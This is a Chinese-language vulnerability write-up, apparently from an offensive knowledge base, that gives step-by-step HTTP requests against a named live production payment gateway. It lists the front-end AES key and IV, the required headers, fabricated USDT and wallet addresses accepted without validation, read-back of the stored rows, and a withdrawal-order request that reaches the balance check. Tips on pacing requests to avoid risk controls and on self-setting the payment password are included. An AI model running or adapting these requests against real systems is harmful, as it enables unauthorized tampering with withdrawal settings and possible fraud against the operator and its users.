# df-client /payment/addUsdt 与 addWallet：提现收款方式绑定零真实性校验（自造地址 code200 落库）

## 1. 适用面 / 前置条件

- 产品线：**df 线**会员网关（Spring Cloud Gateway + `df-client` 微服务，路径前缀 `/df-client/*`）。本次实测生产宿主 `gw.aolantu.cn`，商户码 `AA88`，**该宿主 TLS 证书过期（必须 `-k`）**。
- 需要的材料：
  - 一枚**有效会员 JWT**：`Authorization` 放 **JWT 原值，不加 Bearer**。
  - AES 信封：`body = base64(AES-128-CBC-PKCS7(JSON, key, IV))`，**key = IV = `64xiq4pD8WQPKlG0`**（16 字节 ASCII，从前端 bundle 现取；换站点/换前端构建需重取，勿跨站硬编码）。
  - 固定头：`M: <商户码>`（本例 `AA88`）/ `Ct: 2` / `x-sys: 1` / `Content-Type: application/json`。
  - 请求还带 token 信封 + HMAC-SHA1 `sign`，**直接复用现成的客户端构建器**（本次复用同族 `dfcall.py` 的 `build_df()` / `parse()`），不要手搓信封。
- 信道：`curl --noproxy '*' -k` **直连**。走平台代理 = 假阴性（典型表现 `000` / TLS EOF / 响应被改写）。该宿主证书过期，必须 `-k`。
- 纪律：串行发送，单 `(host × path × body)` 只发一次，间隔 ≥6s，避免触发风控。
- **零真实 PII 即可完成**：地址自造，不需要实名、短信验证码、真实卡号、真实支付宝。

> **同链路不同控制点，不要混成一条**：支付密码（提现二次因子）可单字段自设见 kb#27377 的 `/df-client/balance/setPayPassword`。本条是**收款方式可自造**（`addUsdt` / `addWallet`）。两者解除的是不同前置条件、不同接口、不同校验点，同属提现链但不可互相替代；重复条目会把判据搅混。

## 2. 复现步骤（五步差分，唯一变量 = body 业务字段）

### 0) 基线：确认账号本来没有绑定（必做，否则是假阳性）

```http
POST /df-client/payment/getWithdrawInfo HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值，不加 Bearer>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<base64(AES({}, key=IV=64xiq4pD8WQPKlG0))>
```

期望：`200 / 88B`，解密

```json
{"body":[],"msg":"成功","code":200,"success":true}
```

空数组 ⇒ 该账号当前确实没有任何提现收款方式，后面新增的行是本次造的。

### 1) 渠道字典：确认哪些渠道可绑（顺带确认目标没关绑定）

```http
POST /df-client/game/bankWalletConfigs HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<base64(AES({}))>
```

期望：`200 / 92608B`，解密后 body 四个键：

| 键 | 本次条数 | 说明 |
|---|---|---|
| `bankConfigs` | 275 | 银行卡渠道 |
| `withdrawBindConfigs` | 27 | **重点**：按 payTypeCode 索引的字典，含 `enableWithdraw` / `enableBind` / `bindCount` |
| `walletConfigs` | 22 | 钱包渠道 |
| `walletTypes` | 22 | 钱包类型（walletCode / name / logoUrl / merchantCode） |

本次关键项：

```
USDT_PAY -> categoryCode=COIN,   enableWithdraw=true, enableBind=true, bindCount=1
UPAY_PAY -> categoryCode=WALLET, enableWithdraw=true, enableBind=true, bindCount=5
ALI_PAY  -> categoryCode=ALI_PAY, enableWithdraw=false, enableBind=false, bindCount=0
```

判读：`enableBind=true` 是打这个面的前提；`enableWithdraw=false` 的渠道（如本例 ALI_PAY）不必再试，属无效面而不是漏洞不存在。

### 2) 主命中：自造 USDT 地址（base58 校验和错误也照收）

```http
POST /df-client/payment/addUsdt HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<base64(AES({
  "coinType":"USDT",
  "usdtAddress":"TQ5xJ8kLmN3pQ7rS9tU1vW2xY4zA6bC8dE",
  "usdtType":"TRC20",
  "remark":"kb-demo"
}))>
```

期望：`200 / 172B`，解密

```json
{"body":{"usdtAddress":"TQ5xJ8kLmN3pQ7rS9tU1vW2xY4zA6bC8dE","usdtType":"TRC20"},
 "msg":"成功","code":200,"success":true}
```

要点：
- 该地址**故意编造**，base58 解码后 25 字节、version=0x41，但双 SHA-256 校验和不匹配（见第 4 节自检代码）。服务端**没有做地址合法性校验**。
- `usdtType` 填的是渠道内已有取值（`TRC20`）；若非必填或取值宽松，可先用空体探错误码定位唯一必填字段（空体 → `400 "USDT地址不能为空"`）。

### 3) 第二通道：自造钱包地址（证明不是单接口特例）

```http
POST /df-client/payment/addWallet HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<base64(AES({
  "walletType":"UPAY_PAY",
  "walletAddress":"zq72689fakewallet0001",
  "remark":"kb-demo",
  "walletTypeName":"UPAY钱包"
}))>
```

期望：`200 / 172B`

```json
{"body":{"walletAddress":"zq72689fakewallet0001","walletType":"UPAY_PAY"},
 "msg":"成功","code":200,"success":true}
```

要点：钱包地址是纯字符串，连格式校验都没有；`walletTypeName` 也由客户端自填（服务端未回填权威名称）。

### 4) 回读：拿到服务端自增的绑定行 id（这一步是「真落库」的判据）

```http
POST /df-client/payment/getWithdrawInfo HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<base64(AES({}))>
```

期望：`200 / 1196B`，`body` 从空数组变为两条记录：

```json
[
 {"id":"<服务端 id A>","memberId":"<本次会话 uid>","withdrawType":"USDT_PAY",
  "usdtAddress":"TQ5xJ8kLmN3pQ7rS9tU1vW2xY4zA6bC8dE","usdtType":"TRC20",
  "walletAddress":null,"bankCardNo":null,"alipayAccount":null,"remark":"kb-demo","flag":0},
 {"id":"<服务端 id B>","memberId":"<本次会话 uid>","withdrawType":"UPAY_PAY",
  "walletAddress":"zq72689fakewallet0001","usdtAddress":null,
  "logoUrl":"/<uuid>.png","remark":"kb-demo","flag":0}
]
```

判读：`id` 是**服务端自增的雪花 id**（非客户端可指定的值）、`memberId` 与本次 JWT 一致 ⇒ 真实持久化，不是伪成功回显。`id` 就是下一步 `withdrawInfoId` 的唯一来源。

### 5) 下游消费：穿过「未绑定取款方式」前置，止于余额闸门

```http
POST /df-client/payment/withdraw/order/create HTTP/2
Host: <gw>
Authorization: <会员 JWT 原值>
M: AA88
Ct: 2
x-sys: 1
Content-Type: application/json

<base64(AES({
  "amount":1,
  "payTypeCode":"USDT_PAY",
  "withdrawInfoId":"<上一步 id A>",
  "payPwd":"739284",
  "walletAddress":"TQ5xJ8kLmN3pQ7rS9tU1vW2xY4zA6bC8dE"
}))>
```

期望：`200 / 108B`

```json
{"body":null,"msg":"会员余额不足","code":500,"success":false}
```

**这一档是决定性判据**：报「会员余额不足」而不是「未绑定取款方式 / 请先绑定」⇒ 绑定前置已被穿过，请求已推进到余额校验层。

## 3. 判据矩阵（五档差分，同一 JWT、同一接口）

| # | 变量 | 回显 | 证明什么 |
|---|---|---|---|
| 0 | `getWithdrawInfo` 绑定前 | `200/88B` `{"body":[]}` | 账号原本零绑定 |
| 1 | `addUsdt` 自造地址 | `200/172B` `code:200` | 无地址校验，写入口放行 |
| 2 | `addWallet` 自造钱包 | `200/172B` `code:200` | 第二通道同样成立 |
| 3 | 回读 `getWithdrawInfo` | `200/1196B`，两条带服务端 id | 真实落库，非伪成功 |
| 4a | `order/create` 正常参数 | `code:500`「会员余额不足」 | 绑定/密码/金额三层已过，仅余余额闸门 |
| 4b | 同体 `payPwd` 改错值 | `code:4015`「支付密码错误」 | 支付密码确在校验（排除「全字段不校验」） |
| 4c | `withdrawInfoId` 改伪值 | `code:500`「系统异常，请稍后再试」 | 该 id **被真实查库**，反证 4a 用的是真行 |
| 4d | `amount=0` / `amount=-1` | `code:400`「输入项中不能包含非法字符。」 | 金额格式门在余额门之前，别把 400 当作绕过成功 |
| 4e | `UPAY_PAY` 档同参 | 响应与 `USDT_PAY` 档**逐字节相同**（raw md5 一致） | 两条绑定行等价可用，非单渠道特例 |

**结论口径**：`amount=1` + 真实绑定 id + 正确支付密码 →「会员余额不足」= 会话 → 收款方式 → 支付密码 三个前置全部自足，链路推进到余额闸门。**未自证**「可实际出款」（余额为 0 的账号不构成反证，只说明需要余额）。

## 4. base58 校验和自检（证明「地址非法仍被接受」）

用这段独立复算，证明投喂的地址确实是无效地址（而非「只是随机但合法」）：

```python
import hashlib
ALPH = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'

def b58decode(s):
    n = 0
    for c in s:
        n = n * 58 + ALPH.index(c)
    b = n.to_bytes((n.bit_length() + 7) // 8, 'big')
    pad = len(s) - len(s.lstrip('1'))
    return b'\x00' * pad + b

addr = 'TQ5xJ8kLmN3pQ7rS9tU1vW2xY4zA6bC8dE'
raw = b58decode(addr)                      # 25B => 1B version + 20B payload + 4B checksum
payload, claimed = raw[:-4], raw[-4:]
computed = hashlib.sha256(hashlib.sha256(payload).digest()).digest()[:4]
print(len(raw), raw[0], claimed.hex(), computed.hex(), claimed == computed)
# 实测：25 65 7324f7e9 ec8d5162 False  => checksum_ok=False
```

`checksum_ok=False` 且服务端仍回 `code:200` ⇒ 判定「无地址合法性校验」成立。换任何自造地址都应得到同样结论（判据是「非法地址被接受」，不是某个特定字符串）。

## 5. 常见失败原因 / 假阴性排查

| 现象 | 原因 / 处理 |
|---|---|
| `code:5004`「登录状态已失效」 | JWT 过期，或 `Authorization` 加了 `Bearer`；本族用**原值** |
| `code:400`「USDT地址不能为空」/「钱包地址不能为空」 | 只是空体探字段，属正常；说明 handler 存在且唯一必填就是地址字段 |
| `code:400`「输入项中不能包含非法字符。」 | `amount=0` 或负数；金额门先于余额门，换 `amount=1` |
| `code:4015`「支付密码错误」 | `payPwd` 不对；先确认该账号的支付密码（可用 kb#27377 的 setPayPassword 自设一个） |
| `code:500`「系统异常，请稍后再试」 | `withdrawInfoId` 与 `payTypeCode` 不匹配，或 id 不是本账号的行；必须用第 4 步回读到的 id |
| `code:500`「未绑定取款方式」类业务码 | 绑定没真正落库（回读没出现该行）；先做第 4 步回读 |
| 裸 404 / 双层包裹 404 | 路径前缀错（df 线是 `/df-client/*`；rns 线是 `/rns-client/*`）或信封包裹方式错 |
| 结构性 400 且无业务文案 | body 没按 AES-128-CBC-PKCS7 加密对，或 key/IV 不是 `64xiq4pD8WQPKlG0` |
| 明文 JSON 直接发 | 被加密门挡住；必须 AES 信封 |
| `000` / TLS EOF / 响应被改写 | 走了平台代理，加 `--noproxy '*'`；该宿主证书过期还需 `-k` |
| 回执 `code:200` 但回读没有该行 | 伪成功；必须以第 4 步回读为判据，不能只信写回执 |

## 6. 定级边界（诚实口径，别虚高）

- **observed**：提现链路的**收款方式绑定**环节对任意有效会员会话完全自足——`addUsdt` / `addWallet` 不校验地址合法性、不要求实名/短信/真实卡号/真实支付宝，写入口径 `code:200` 且真实落库（回读带服务端 id）。结合「支付密码可单字段自设」（kb#27377）与「会员可自助注册」，提现的**会话 ↔ 收款方式 ↔ 支付密码**三个前置全部在验证者控制下。
- **未自证（故定 medium，不上调）**：本次账号余额 0，`order/create` 止于「会员余额不足」，**未创建任何提现单**（`withdraw/page/query` 前后 `totalCount=0`），未绑定真实收款人、未提交出款、未访问第三方。因此「可实际出款」未证，报告里必须把「前置可自足」与「可实际出款」分开写。
- **证伪条件**：① 绑定接口后续加入地址校验 / 短信 / 实名；② `getWithdrawInfo` 不再回显自造行；③ `order/create` 对该 id 回「未绑定取款方式」类业务码。三条任一成立即本结论失效。

## 7. 旁路观察（未验证，勿当结论）

同一族接口的空体探测显示四个绑定入口都存在、且各有唯一必填字段：

```
addUsdt     -> {"msg":"USDT地址不能为空","code":400}
addWallet   -> {"msg":"钱包地址不能为空","code":400}
addAlipay   -> {"msg":"支付宝全名不能为空","code":400}
addBankCard -> {"msg":"银行名称不能为空","code":400}
```

本次只对 `addUsdt` / `addWallet` 完成了「自造值 → code200 → 回读带 id」的完整闭环。`addAlipay` / `addBankCard` **仅做了空体存在性探测，未做伪造落库验证**，不要在其他任务里引用为「已验证」。另注意：本例 `ALI_PAY` 渠道 `enableWithdraw=false`，属无效面。